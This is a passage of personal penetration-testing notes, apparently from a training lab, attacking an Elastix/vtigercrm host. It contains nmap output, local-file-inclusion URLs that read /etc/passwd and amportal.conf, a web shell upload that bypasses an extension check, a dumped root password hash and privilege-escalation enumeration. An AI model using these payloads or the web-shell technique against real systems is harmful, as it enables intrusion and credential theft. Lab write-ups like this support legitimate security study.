|_mysql-info: ERROR: Script execution failed (use -d to debug)
4190/tcp open sieve?
4445/tcp open upnotifyp?
4559/tcp open hylafax?
5038/tcp open asterisk Asterisk Call Manager 1.1
MAC Address: 00:50:56:89:23:F0 (VMware)
Aggressive OS guesses: Linux 2.6.18


//Manual finger printing
We know FREE PBX is not installed
RoundCubeMail          0.3.1
Elastix
 elastix     2.2.0     14
openfire elastix exploit
  openfire     3.5.1        2
asterisk call manager 1.1




https://10.11.1.217/vtigercrm/graph.php?current_language=../../../../../../../../
/etc/amportal.conf%00&module=var/www/cgi-bin

Read the text on the screen google it

## Page 418

//discovery of first LFI


The use of this :
https://10.11.1.217/vtigercrm/modules/com_vtiger_workflow/sortfieldsjson.p
hp?module_name=../../../../../../../../etc/passwd%00
https://10.11.1.217/vtigercrm/modules/com_vtiger_workflow/sortfieldsjson.php?module_name=../
../../../../../../../etc/passwd%00


We used lfi for the logo to be uploaded with CRM5
Settings -> settings company details.


WE upload logo as "c99.php;.jpg" then use burp suite to intercept it and
change the file extension to c99.php
The use of b374k is always very helpful better than c99.php


https://10.11.1.217/vtigercrm/test/

This is the LFI way :

https://10.11.1.217/vtigercrm/test/logo/c99.php
For some reason it didn’t work again so I used b374k.php shell which is amazing
https://webshell.co/

Linux enumeration :
//shadow file was attempted to be cracked but no results

root:$1$uF5XC.Im$8k0Gkw4wYaZkNzuOuySIx/:16902:0:99999:7:::

## Page 419

The machine is running :

CentOS release 5.6 (Final)
/tmp>uname -mrs
Linux 2.6.18-238.12.1.el5 i686
/tmp>


//An email for the user asterisk which we were logged in as but nothing
really about it l


Thu, 21 Apr 2016 00:37:01 -0400 - No event handler for event 'fullybooted'

From asterisk@hotline.localdomain Tue May 15 08:40:14 2018
Return-Path: <asterisk@hotline.localdomain>
X-Original-To: asterisk
Delivered-To: asterisk@hotline.localdomain
Received: by hotline.localdomain (Postfix, from userid 100)
     id A8215D2BDF; Tue, 15 May 2018 08:40:14 -0400 (EDT)
From: root@hotline.localdomain (Cron Daemon)
To: asterisk@hotline.localdomain
Subject: Cron <asterisk@hotline> /var/lib/asterisk/bin/freepbx-cron-
scheduler.php
Content-Type: text/plain; charset=UTF-8

## Page 420

Auto-Submitted: auto-generated
X-Cron-Env: <SHELL=/bin/sh>
X-Cron-Env: <HOME=/var/lib/asterisk>
X-Cron-Env: <PATH=/usr/bin:/bin>
X-Cron-Env: <LOGNAME=asterisk>
X-Cron-Env: <USER=asterisk>
Message-Id: <20180515124014.A8215D2BDF@hotline.localdomain>
Date: Tue, 15 May 2018 08:37:01 -0400 (EDT)

Tue, 15 May 2018 08:37:01 -0400 - Got event.. fullybooted
Tue, 15 May 2018 08:37:01 -0400 - No event handler for event 'fullybooted'




After looking around I noticed the "sudo -l" command shows a lot of
commands are available as sudo to the asterisk user
